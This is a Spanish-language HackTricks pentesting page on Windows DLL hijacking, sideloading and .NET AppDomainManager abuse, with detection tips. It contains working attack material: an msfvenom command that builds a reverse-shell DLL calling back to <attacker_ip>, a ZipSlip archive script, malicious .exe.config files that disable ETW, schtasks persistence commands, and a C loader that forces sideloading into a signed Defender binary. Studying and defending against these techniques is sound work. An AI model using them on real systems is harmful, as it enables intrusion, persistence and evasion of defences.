# <span class="translation-source-anchor" id="dll-hijacking"></span>Secuestro de DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Información básica

El secuestro de DLL consiste en manipular una aplicación de confianza para que cargue una DLL maliciosa. Este término abarca varias tácticas, como **la suplantación, la inyección y la carga lateral de DLL**. Se utiliza principalmente para ejecutar código y lograr persistencia y, con menor frecuencia, para escalar privilegios. Aunque aquí el enfoque está en la escalada de privilegios, el método de secuestro es el mismo para todos estos objetivos.

### <span class="translation-source-anchor" id="common-techniques"></span>Técnicas habituales

Se emplean varios métodos para secuestrar DLL, cada uno con una eficacia que depende de la estrategia de carga de DLL de la aplicación:<sup>[[4]](#references)</sup>

1. **Sustitución de DLL**: Reemplazar una DLL auténtica por una maliciosa, opcionalmente mediante DLL Proxying para conservar la funcionalidad de la DLL original.
2. **Secuestro del orden de búsqueda de DLL**: Colocar la DLL maliciosa en una ruta de búsqueda anterior a la de la legítima, aprovechando el patrón de búsqueda de la aplicación.
3. **Secuestro de DLL fantasma**: Crear una DLL maliciosa para que la aplicación la cargue al creer que se trata de una DLL necesaria que no existe.
4. **Redirección de DLL**: Modificar parámetros de búsqueda, como `%PATH%` o los archivos `.exe.manifest` / `.exe.local`, para dirigir la aplicación a la DLL maliciosa.
5. **Sustitución de DLL de WinSxS**: Sustituir la DLL legítima por una maliciosa en el directorio WinSxS, un método que suele asociarse con la carga lateral de DLL.
6. **Secuestro de DLL mediante rutas relativas**: Colocar la DLL maliciosa en un directorio controlado por el usuario junto con una copia de la aplicación, de forma similar a las técnicas de Binary Proxy Execution.

Una aplicación también puede implementar su **propio cargador de DLL**. Un proceso con privilegios puede recorrer un directorio secundario, como `Libraries` o `Plugins`, y pasar una DLL seleccionada a un proceso auxiliar, con independencia del orden normal de búsqueda de DLL de Windows. Si otra cuenta puede crear archivos en ese directorio concreto, considéralo un indicio que merece revisión: confirma la identidad del proceso, la ACL efectiva del directorio, la regla de selección de archivos y la existencia de una operación de carga que pueda alcanzarse. Que un directorio situado junto a un ejecutable permita la escritura no demuestra que el proceso cargue DLL desde él.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Adición de importaciones a un PE tras la instalación

La carga lateral clásica deja intacto el PE de confianza y aprovecha la resolución de nombres de DLL. La **adición de importaciones**, en cambio, modifica un PE que el programa de confianza ya carga. El atacante añade un descriptor de importación y las entradas asociadas de búsqueda y de la IAT para una DLL controlada por él. Cuando Windows resuelve de forma recursiva esa dependencia, carga la DLL añadida y ejecuta su código de inicialización dentro del proceso, que por lo demás es legítimo. Se trata de una modificación del PE en disco, no de la misma operación que sustituir un puntero a función de la IAT en un proceso en ejecución mediante un hook.<sup>[[31]](#references)[[32]](#references)</sup>

El PE modificado puede ser una DLL intermedia del proveedor, en lugar del ejecutable que inicia el usuario o el Programador de tareas. Una secuencia reutilizable es la siguiente:<sup>[[32]](#references)</sup>

1. Copiar el ejecutable legítimo y sus dependencias a un directorio controlado por el atacante.
2. Modificar las estructuras de importación de una dependencia para que hagan referencia a la DLL maliciosa, conservando las exportaciones esperadas y el comportamiento normal de la dependencia.
3. Configurar una entrada de inicio automático o una tarea programada para iniciar el ejecutable legítimo. El cargador carga la dependencia modificada y después la DLL recién importada. Consulta [Escalada de privilegios mediante entradas de inicio automático](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) para enumerar tareas.
4. Evitar las operaciones costosas dentro de `DllMain`; el cargador observado creó un hilo de trabajo y continuó allí el descifrado por etapas.

Esto difiere de una vulneración de la cadena de suministro del proveedor cuando el paquete del proveedor está limpio y la modificación de las importaciones se produce después de la instalación. Examina todos los módulos del directorio preparado, no solo el EXE anfitrión: compara las listas de importaciones y los hashes de las dependencias con los de una instalación que se sepa legítima, verifica las firmas e investiga los binarios del proveedor iniciados desde ubicaciones inesperadas que permitan la escritura, como `C:\ProgramData`. Una tarea programada que apunte a una copia de un programa de informes de fallos o de actualización en uno de esos directorios es un punto de partida especialmente útil para la investigación.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Secuestro de AppDomainManager (`<exe>.config` + ensamblado del atacante)

La carga lateral clásica de DLL no es la única forma de hacer que un proceso de confianza de **.NET Framework** cargue código de un atacante. Si el ejecutable objetivo es una aplicación **administrada**, el CLR también consulta un **archivo de configuración de la aplicación** cuyo nombre deriva del ejecutable (por ejemplo, `Setup.exe.config`). Ese archivo puede definir un **AppDomainManager** personalizado. Si la configuración apunta a un ensamblado controlado por el atacante y situado junto al EXE, el CLR lo carga **antes de que se ejecute el código normal de la aplicación**, dentro del proceso de confianza.<sup>[[24]](#references)</sup>

Según el esquema de configuración de .NET Framework de Microsoft, tanto `<appDomainManagerAssembly>` como `<appDomainManagerType>` deben estar presentes para que se utilice el administrador personalizado.<sup>[[16]](#references)[[17]](#references)</sup>

Configuración mínima:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Gestor mínimo:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Notas prácticas:
- Esta técnica es **específica de .NET Framework**. Depende del análisis de la configuración por parte del CLR, no del orden de búsqueda de DLL de Win32.
- El host debe ser realmente un **EXE administrado**. Comprobación rápida: `sigcheck -m target.exe`, `corflags target.exe` o comprobar si los metadatos PE contienen el **CLR Runtime Header**.
- El nombre del archivo de configuración debe coincidir exactamente con el del ejecutable (`<binary>.config`) y, por lo general, se encuentra **junto al EXE**.
- Esto resulta útil con **binarios firmados de Microsoft o de otros proveedores** porque el EXE de confianza permanece intacto mientras el ensamblado administrado malicioso se ejecuta dentro de su proceso.
- Si ya tienes un directorio de instalación o actualización en el que puedes escribir, el secuestro de AppDomainManager puede usarse como **primera etapa**, seguido de sideloading clásico de DLL o carga reflectiva en etapas posteriores.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Un tipo AppDomainManager firmado como gadget de archivo de configuración

El secuestro habitual de la configuración de AppDomainManager descrito arriba apunta a un ensamblado del atacante. Otra vía en .NET Framework utiliza un **ensamblado firmado**, colocado junto al host o accesible por otros medios, cuyo tipo de administrador lee datos de un archivo auxiliar controlado por el atacante. El atacante sigue necesitando controlar el `.exe.config` adyacente al host administrado y los archivos secundarios; la firma del ensamblado seleccionado no hace que los datos de configuración que recibe sean seguros. El mecanismo de configuración es un comportamiento establecido de AppDomainManager, mientras que el encadenamiento con un tipo firmado descrito a continuación se observó en el análisis de NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

En esa cadena, la configuración selecciona `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` de `Microsoft.HostIntegration.Connectors`. Durante su inicialización, busca `fabric.config` en el directorio de la aplicación. Una entrada `customType` indica `System.Resources.ResXResourceSet` y proporciona `Resources.resx` como argumento de su constructor, con lo que se llega a un analizador de recursos sin distribuir una DLL de administrador creada por el atacante. Esto requiere que el ensamblado firmado relacionado con AppFabric y las clases del framework mencionadas puedan resolverse en el objetivo; no es una propiedad universal de cualquier EXE administrado.<sup>[[35]](#references)</sup> Un AppDomainManager configurado también requiere una aplicación de plena confianza; de lo contrario, el CLR lanza `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

El contenido de `Resources.resx` es el punto de deserialización, no simplemente un archivo de datos; véase [RESX a BinaryFormatter y XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). En la fase descrita, el cargador de XAML también derivaba su clave AES del hash SHA-256 de la **línea de comandos completa del proceso anfitrión en minúsculas** y usaba los primeros 16 bytes del blob decodificado como IV. Por tanto, intentar reproducir la carga de los archivos con una línea de comandos diferente hace que el descifrado falle antes de que se cargue el siguiente XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager como descargador e iniciador de una tarea programada

Un patrón de intrusión habitual consiste en combinar el EXE administrado de confianza con un `*.config` malicioso y una DLL de AppDomainManager maliciosa que actúa únicamente como **un pequeño iniciador**:<sup>[[25]](#references)</sup>

1. El usuario inicia un instalador o actualizador de .NET firmado desde una ubicación verosímil, como `%USERPROFILE%\Downloads`.
2. El archivo de configuración adyacente hace que el CLR cargue el ensamblado del atacante **antes** de que comience la lógica de la aplicación legítima.
3. El administrador malicioso aplica una **restricción basada en la ruta** (por ejemplo, solo continúa si el EXE anfitrión se ejecuta desde `Downloads`, y solo permite que la segunda fase se ejecute desde `%LOCALAPPDATA%`).
4. Si se supera la comprobación, descarga el payload real en una ruta en la que el usuario puede escribir, como `%LOCALAPPDATA%\PerfWatson2.exe`, y establece persistencia mediante una tarea programada.

Por qué importa esta variante:
- El EXE anfitrión firmado permanece intacto, por lo que un análisis inicial que solo calcule el hash del binario principal puede pasar por alto la intrusión.
- El **antianálisis basado en rutas** simple es habitual: mover el conjunto ZIP/EXE/DLL al Escritorio, a Temp o a una ruta de sandbox puede romper deliberadamente la cadena.
- La DLL de AppDomainManager de primera fase puede seguir siendo pequeña y generar poco ruido mientras el implante real se descarga más adelante.

Ejemplo mínimo de persistencia que se observa con frecuencia en este patrón:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notas:
- ` /rl highest` significa **el nivel más alto disponible** para ese usuario o sesión; por sí solo, no garantiza una escalada a SYSTEM.
- Esta técnica suele clasificarse mejor como **ejecución/persistencia mediante el abuso de la configuración de .NET** que como un secuestro clásico del orden de búsqueda de DLL ausentes, aunque los operadores suelen encadenar ambas técnicas.

Indicadores para la detección:
- Ejecutables .NET firmados iniciados desde **rutas de extracción de ZIP**, `Downloads`, `%TEMP%` u otras carpetas en las que el usuario puede escribir, con un `<exe>.config` **ubicado junto a ellos**.
- Nuevas tareas programadas cuya acción apunta a `%LOCALAPPDATA%`, `%APPDATA%` o `Downloads` y cuyos nombres imitan los de actualizadores de navegadores o proveedores.
- Procesos de arranque de código administrado de corta duración que descargan inmediatamente otro EXE y luego inician `schtasks.exe`.
- Muestras que terminan prematuramente a menos que la ruta del ejecutable coincida con un directorio esperado del perfil de usuario.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Secuestro de una tarea programada existente para volver a ejecutar la cadena de carga lateral

Para detectar persistencia, no busque únicamente la **creación de una tarea nueva**. Algunos grupos de intrusión esperan a que un instalador legítimo cree una **tarea de actualización normal** y luego **reescriben la acción de la tarea** para que el nombre, el autor y el desencadenador existentes sigan resultando familiares a los defensores.

Procedimiento reutilizable:
1. Instale o ejecute el software legítimo e identifique la tarea que crea normalmente.
2. Exporte el XML de la tarea y anote los valores actuales de `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Sustituya únicamente la acción para que la tarea inicie su **EXE anfitrión de confianza** desde un directorio de preparación en el que el usuario pueda escribir; ese ejecutable cargará después el payload real mediante carga lateral o carga a través de AppDomain.
4. Vuelva a registrar la tarea con el mismo nombre en lugar de crear un nuevo artefacto de persistencia evidente.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Por qué es más sigiloso:
- El nombre de la tarea puede seguir pareciendo legítimo (por ejemplo, el de un actualizador de un proveedor).
- El **servicio Programador de tareas** la inicia, por lo que la validación de procesos padre y antecesores suele mostrar la cadena de programación esperada en lugar de `explorer.exe`.
- Los equipos de DFIR que solo buscan **nombres de tareas nuevos** pueden pasar por alto una tarea cuyo registro ya existía, pero cuya acción ahora apunta a `%LOCALAPPDATA%`, `%APPDATA%` u otra ruta controlada por el atacante.

Puntos de partida para una búsqueda rápida:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Compare el XML de `C:\Windows\System32\Tasks\*` y los metadatos de `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` con una referencia.
- Genere una alerta cuando una **tarea de actualización que parece ser de un proveedor** se ejecute desde **directorios en los que el usuario puede escribir** o inicie un EXE de .NET con un archivo `*.config` en el mismo directorio.

> [!TIP]
> Para consultar una cadena paso a paso que combina la preparación mediante HTML, configuraciones AES-CTR e implantes .NET con DLL sideloading, revise el procedimiento siguiente.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Vinculación de una etapa cargada mediante sideloading a la línea de comandos del servicio

Una DLL cargada mediante sideloading puede requerir algo más que el EXE anfitrión y el nombre de DLL esperados. Mandiant describió un loader que vincula el descifrado del payload a un argumento de la línea de comandos y al nombre de su ejecutable anfitrión.<sup>[[33]](#references)</sup> En una cadena posterior respaldada por un servicio, un anfitrión legítimo copiado cargaba un `mscoree.dll` situado junto a él, que exportaba `LockClrVersion` y descifraba su etapa incrustada solo después de derivar una clave AES-128 del argumento del servicio y del nombre base del ejecutable anfitrión. Cada entrada se truncaba o se rellenaba con NUL hasta alcanzar 16 bytes; la clave, calculada byte a byte, era `argument XOR embedded_key XOR executable_basename`, y después el payload se descifraba con AES-CBC sin padding. Cambiar el nombre del anfitrión o iniciarlo sin el argumento esperado cambia la clave e impide que esta etapa se descifre, aunque la DLL siga cargándose. Conserve el argumento exacto de la línea de comandos y el nombre base al reproducir o analizar esta variante.<sup>[[34]](#references)</sup>

Esta es una **condición para activar el payload añadida al DLL side-loading ordinario**, no una nueva regla del orden de búsqueda de DLL ni, por sí sola, un mecanismo de escalada de privilegios. El contexto de seguridad del servicio determina el nivel de privilegios resultante. El [procedimiento de C2 mediante incidencias y archivos de GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) documenta por separado el transporte posterior.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Cómo encontrar DLL que faltan

La forma más habitual de encontrar DLL que faltan en un sistema es ejecutar [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) de sysinternals y **establecer** los **2 filtros siguientes**:

![Técnicas habituales - Cómo encontrar DLL que faltan: la forma más habitual de encontrar DLL que faltan en un sistema es ejecutar procmon de sysinternals y establecer los 2 filtros siguientes](<../../../images/image (961).png>)

![Técnicas habituales - Cómo encontrar DLL que faltan: la forma más habitual de encontrar DLL que faltan en un sistema es ejecutar procmon de sysinternals y establecer los 2 filtros siguientes](<../../../images/image (230).png>)

y mostrar únicamente la **actividad del sistema de archivos**:

![Técnicas habituales - Cómo encontrar DLL que faltan: mostrar únicamente la actividad del sistema de archivos](<../../../images/image (153).png>)

Si busca **DLL que faltan en general**, **deje** la captura en marcha durante unos **segundos**.\
Si busca una **DLL que falta en un ejecutable concreto**, establezca otro filtro, como **"Process Name" "contains" `<exec name>`**, ejecute el programa y detenga la captura de eventos.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Explotación de DLL que faltan

Para escalar privilegios, busque una **DLL que un proceso privilegiado intenta cargar** desde una ubicación en la que usted pueda escribir. Esto puede suceder si controla un directorio que se busca antes que el directorio que contiene la DLL legítima, o si la DLL solicitada no existe y usted puede escribir en uno de los directorios en los que se busca.

### <span class="translation-source-anchor" id="dll-search-order"></span>Orden de búsqueda de DLL

**En la** [**documentación de Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **puede encontrar cómo se cargan las DLL en concreto.**

Las **aplicaciones de Windows** buscan DLL siguiendo un conjunto de **rutas de búsqueda predefinidas**, en un orden determinado. El DLL hijacking ocurre cuando se coloca estratégicamente una DLL maliciosa en uno de estos directorios para que se cargue antes que la DLL auténtica. Una forma de evitarlo es asegurarse de que la aplicación utilice rutas absolutas al referirse a las DLL que necesita.

A continuación puede ver el **orden de búsqueda de DLL en sistemas de 32 bits**:

1. El directorio desde el que se cargó la aplicación.
2. El directorio del sistema. Utilice la función [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) para obtener la ruta de este directorio.(_C:\Windows\System32_)
3. El directorio del sistema de 16 bits. No hay ninguna función que obtenga la ruta de este directorio, pero se busca en él. (_C:\Windows\System_)
4. El directorio de Windows. Utilice la función [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) para obtener la ruta de este directorio.
   1. (_C:\Windows_)
5. El directorio actual.
6. Los directorios incluidos en la variable de entorno PATH. Tenga en cuenta que esto no incluye la ruta por aplicación especificada mediante la clave de registro **App Paths**. La clave **App Paths** no se utiliza al calcular la ruta de búsqueda de DLL.

Ese es el orden de búsqueda **predeterminado** con **SafeDllSearchMode** habilitado. Cuando está deshabilitado, el directorio actual pasa al segundo lugar. Para deshabilitar esta función, cree el valor de registro **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** y establézcalo en 0 (está habilitada de forma predeterminada).

Si se llama a la función [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) con **LOAD_WITH_ALTERED_SEARCH_PATH**, la búsqueda comienza en el directorio del módulo ejecutable que **LoadLibraryEx** está cargando.

Por último, una DLL puede cargarse mediante una ruta absoluta en lugar de por su nombre. En ese caso, Windows busca la propia DLL solo en esa ruta; las dependencias solicitadas por su nombre siguen el orden de búsqueda aplicable.

Hay otras formas de modificar el orden de búsqueda, pero no voy a explicarlas aquí.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Encadenamiento de una escritura arbitraria de archivos con un hijacking de DLL faltante

**Técnica relacionada:** [cambio de punto de montaje condicionado por oplock frente a una remediación privilegiada](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Utilice filtros de **ProcMon** (`Process Name` = EXE objetivo, `Path` termina en `.dll`, `Result` = `NAME NOT FOUND`) para recopilar los nombres de las DLL que el proceso intenta localizar sin encontrarlas.<sup>[[14]](#references)</sup>
2. Si el binario se ejecuta mediante una **tarea programada o un servicio**, al colocar una DLL con uno de esos nombres en el **directorio de la aplicación** (primera entrada del orden de búsqueda), esta se cargará en la siguiente ejecución. En un caso de un escáner .NET, el proceso buscó `hostfxr.dll` en `C:\samples\app\` antes de cargar la copia real desde `C:\Program Files\dotnet\fxr\...`.
3. Cree una DLL con el payload (por ejemplo, una reverse shell) y cualquier exportación: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Si el mecanismo del que dispone es una **escritura arbitraria de estilo ZipSlip**, prepare un ZIP cuya entrada salga del directorio de extracción para que la DLL acabe en la carpeta de la aplicación:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Entrega el archivo comprimido a la bandeja de entrada o al recurso compartido supervisado; cuando la tarea programada vuelva a iniciar el proceso, este cargará la DLL maliciosa y ejecutará tu código con la cuenta de servicio.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Ubicación determinada por la configuración en un directorio de carga lateral de DLL

Una **configuración de recursos** obtenida de forma remota, y no solo un manifiesto de actualización de ejecutables, puede determinar dónde guarda un cliente los archivos descargados. En las versiones afectadas de Sogou Input Method para Windows anteriores a la 16.10, `SGTool.exe --appid=scdreg -update` obtenía por HTTP la configuración de iconos de diccionarios de marca. La respuesta utilizaba AES-256-CBC con una clave y un IV incrustados en `SGTool.exe`, por lo que el cifrado no autenticaba al servidor. Un atacante que controlara la resolución DNS o la respuesta HTTP podía suministrar una configuración cifrada de reemplazo. Sus URL de descarga, los valores correspondientes de `md5` y los campos de destino `icon` podían modificarse conjuntamente; la suma de comprobación validaba los archivos elegidos por el atacante, no su origen en el proveedor.<sup>[[36]](#references)</sup>

Sigue la secuencia **campo de configuración → archivo guardado → desencadenante de ejecución**. En este caso, las entradas de iconos falsificadas guardaban un ejecutable firmado como `\SogouInput\Components\SogouComMgr.exe` y una DLL como `\SogouInput\Components\libcef.dll`. Una instalación o carga posterior de un componente iniciaba el gestor sustituido, que cargaba la DLL adyacente. Como alternativa, el gestor legítimo podía iniciar el ejecutable auxiliar preparado desde un directorio `\Components\biz_center\<version_number>\` con número de versión al procesar `-invoke BizCenterComBundle BizCenterCom`; entonces, el auxiliar cargaba lateralmente la DLL vecina. Estas vías no pueden utilizarse simultáneamente: la primera sustituye al gestor que necesita la segunda. Ambas pueden alterar el funcionamiento de la aplicación, y una nueva versión del componente puede eludir el directorio preparado con número de versión. La ejecución se produce en el contexto del componente, no necesariamente con privilegios elevados. Para conocer el límite de confianza relacionado con los metadatos y las sumas de comprobación no autenticados, consulta [el secuestro del actualizador automático](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Forzar la carga lateral mediante RTL_USER_PROCESS_PARAMETERS.DllPath

Una forma avanzada de influir de manera determinista en la ruta de búsqueda de DLL de un proceso recién creado consiste en establecer el campo DllPath de RTL_USER_PROCESS_PARAMETERS al crear el proceso con las API nativas de ntdll. Al proporcionar aquí un directorio controlado por el atacante, se puede forzar a un proceso objetivo que resuelva una DLL importada por nombre (sin una ruta absoluta y sin utilizar las opciones de carga segura) a cargar una DLL maliciosa desde ese directorio.

Idea clave
- Construye los parámetros del proceso con RtlCreateProcessParametersEx y proporciona un DllPath personalizado que apunte a la carpeta que controlas (por ejemplo, el directorio donde se encuentra tu dropper o desempaquetador).
- Crea el proceso con RtlCreateUserProcess. Cuando el binario objetivo resuelva una DLL por nombre, el cargador consultará el DllPath proporcionado durante la resolución, lo que permitirá una carga lateral fiable incluso si la DLL maliciosa no está en el mismo directorio que el EXE objetivo.

Notas/limitaciones
- Esto afecta al proceso hijo que se está creando; es distinto de SetDllDirectory, que solo afecta al proceso actual.
- El objetivo debe importar una DLL o cargarla mediante LoadLibrary por nombre (sin una ruta absoluta y sin utilizar LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Las DLL de KnownDLLs y las rutas absolutas codificadas de forma fija no pueden secuestrarse. Las exportaciones reenviadas y SxS pueden alterar el orden de precedencia.

Ejemplo mínimo en C (ntdll, cadenas de caracteres anchos, gestión simplificada de errores):

<details>
<summary>Ejemplo completo en C: forzar la carga lateral de DLL mediante RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Ejemplo de uso operativo
- Coloca una xmllite.dll maliciosa (que exporte las funciones necesarias o actúe como proxy de la auténtica) en tu directorio DllPath.
- Inicia un binario firmado del que se sepa que busca xmllite.dll por nombre mediante la técnica anterior. El cargador resuelve la importación a través del DllPath proporcionado y carga tu DLL mediante sideloading.

Se ha observado esta técnica en ataques reales para ejecutar cadenas de sideloading de varias etapas: un lanzador inicial deposita una DLL auxiliar, que después inicia un binario firmado por Microsoft y vulnerable a hijacking con un DllPath personalizado para forzar la carga de la DLL del atacante desde un directorio de preparación.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Hijacking de AppDomainManager de .NET mediante `.exe.config`

Para los objetivos de **.NET Framework**, el sideloading puede realizarse **antes de `Main()`** sin parchear la memoria, aprovechando el archivo **`.exe.config`** adyacente a la aplicación. En lugar de depender únicamente del orden de búsqueda de DLL de Win32, el atacante coloca un EXE legítimo de .NET junto a un archivo de configuración malicioso y uno o varios ensamblados bajo su control.

Cómo funciona la cadena:<sup>[[15]](#references)[[22]](#references)</sup>
1. El EXE anfitrión se inicia y el **CLR lee `<exe>.config`**.
2. La configuración establece **`<appDomainManagerAssembly>`** y **`<appDomainManagerType>`** para que el entorno de ejecución cree una instancia de un `AppDomainManager` controlado por el atacante.
3. El gestor malicioso obtiene **ejecución previa a `Main()`** dentro del proceso anfitrión de confianza.
4. La misma configuración puede forzar al CLR a resolver primero los ensamblados locales (por ejemplo, `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) y puede debilitar la validación y la telemetría del entorno de ejecución sin parcheo en línea.

Patrón típico de una campaña (el anidamiento exacto puede variar según la directiva o la versión del CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Por qué resulta útil:
- **`<probing privatePath="."/>`** mantiene la resolución de ensamblados en el directorio de la aplicación, lo que convierte la carpeta en una superficie predecible para la carga lateral.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** trasladan la ejecución al código del atacante durante la inicialización del CLR, antes de que se ejecute la lógica legítima de la aplicación.<sup>[[16]](#references)[[17]](#references)</sup>
